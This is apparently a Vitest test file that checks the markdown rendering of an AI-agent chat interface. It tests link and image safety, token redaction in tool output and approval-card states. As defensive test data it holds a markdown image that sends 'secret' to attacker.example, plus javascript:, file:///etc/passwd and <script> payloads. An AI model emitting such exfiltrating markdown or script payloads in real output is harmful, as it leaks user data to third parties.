import { fireEvent, render, screen } from '@testing-library/react'
import { describe, expect, it, vi } from 'vitest'
import ThreadView from './ThreadView'
import { ToolStepRow } from './ToolStepList'

const show = (text: string) => render(<ThreadView entries={[{ key: 'a', kind: 'assistant', text }]} working={false} />)

describe('ThreadView markdown safety', () => {
  it('rendersAnImageAsTextWithNoImgElementAndNoRequest', () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch')
    const { container } = show('Look ![chart](https://attacker.example/?d=secret) and <img src="https://attacker.example/x">')

    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/\[image: chart \(https:\/\/attacker\.example\/\?d=secret\)\]/)).toBeInTheDocument()
    expect(fetchSpy).not.toHaveBeenCalled()
    fetchSpy.mockRestore()
  })

  it.each(['javascript:alert(1)', 'data:text/html;base64,AAAA', 'vbscript:x', 'file:///etc/passwd'])('doesNotMakeA%sLink', (href) => {
    const { container } = show(`[click me](${href})`)

    expect(container.querySelector('a')).toBeNull()
    expect(screen.getByText('click me')).toBeInTheDocument()
  })

  it('opensHttpsLinksInANewTabWithoutLeakingTheOpener', () => {
    show('[docs](https://example.com/a)')

    const link = screen.getByRole('link', { name: 'docs' })
    expect(link).toHaveAttribute('href', 'https://example.com/a')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow')
  })

  it('allowsMailtoAndKeepsRawHtmlEscaped', () => {
    const { container } = show('[mail](mailto:a@b.c) <script>alert(1)</script>')

    expect(screen.getByRole('link', { name: 'mail' })).toHaveAttribute('href', 'mailto:a@b.c')
    expect(container.querySelector('script')).toBeNull()
  })

  it('doesNotShowCopiedWhenClipboardApiIsUnavailable', async () => {
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard')
    Object.defineProperty(navigator, 'clipboard', { value: undefined, configurable: true })

    try {
      show('Hello world')
      fireEvent.click(screen.getByRole('button', { name: 'Copy response' }))
      await Promise.resolve()

      expect(screen.queryByText('Copied')).toBeNull()
      expect(screen.getByText('Copy')).toBeInTheDocument()
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original)
    }
  })

  it('redactsPlanTokenInBothToolArgumentsAndOutput', () => {
    render(
      <ToolStepRow
        now={Date.now()}
        entry={{
          key: 't1',
          kind: 'tool',
          name: 'squid_plan_deploy',
          status: 'ok',
          argumentsJson: '{"token":"secret-arg-token","releaseId":2}',
          preview: '{"token":"sqp1.secret-output-token","risk":"High"}\nNext step: call squid_apply_plan',
        }}
      />,
    )

    const text = screen.getByTestId('tool-row').textContent ?? ''
    expect(text).not.toContain('secret-arg-token')
    expect(text).not.toContain('sqp1.secret-output-token')
    expect(text).toContain('[redacted]')
    expect(text).toContain('Next step: call squid_apply_plan')
  })

  it('I1: neverShowsApproveOrRejectForAFinishedApprovalEntryWithoutAnOutcome', () => {
    render(
      <ThreadView
        entries={[
          {
            key: 'approval-p-old',
            kind: 'approval',
            finished: true,
            approval: {
              planId: 'p-old',
              toolCallId: 'call-1',
              expiresAt: '2026-12-20T10:00:00Z',
              outcome: null,
              confirmation: {
                planId: 'p-old',
                risk: 'High',
                expiresAt: '2026-12-20T10:00:00Z',
                operations: [{ ref: 'op1', operationId: 'Deployment_CreateDeployment', summary: 'Deploy Web Shop 1.1.0 to Staging' }],
              },
            },
          },
        ]}
        working={false}
        approvalActions={{ busyId: null, onApprove: vi.fn(), onReject: vi.fn() }}
      />,
    )

    expect(screen.queryByTestId('approval-card')).toBeNull()
    expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull()
    expect(screen.queryByRole('button', { name: 'Reject' })).toBeNull()
    expect(screen.getByTestId('approval-outcome')).toHaveTextContent('Not decided: the run was stopped')
  })
})
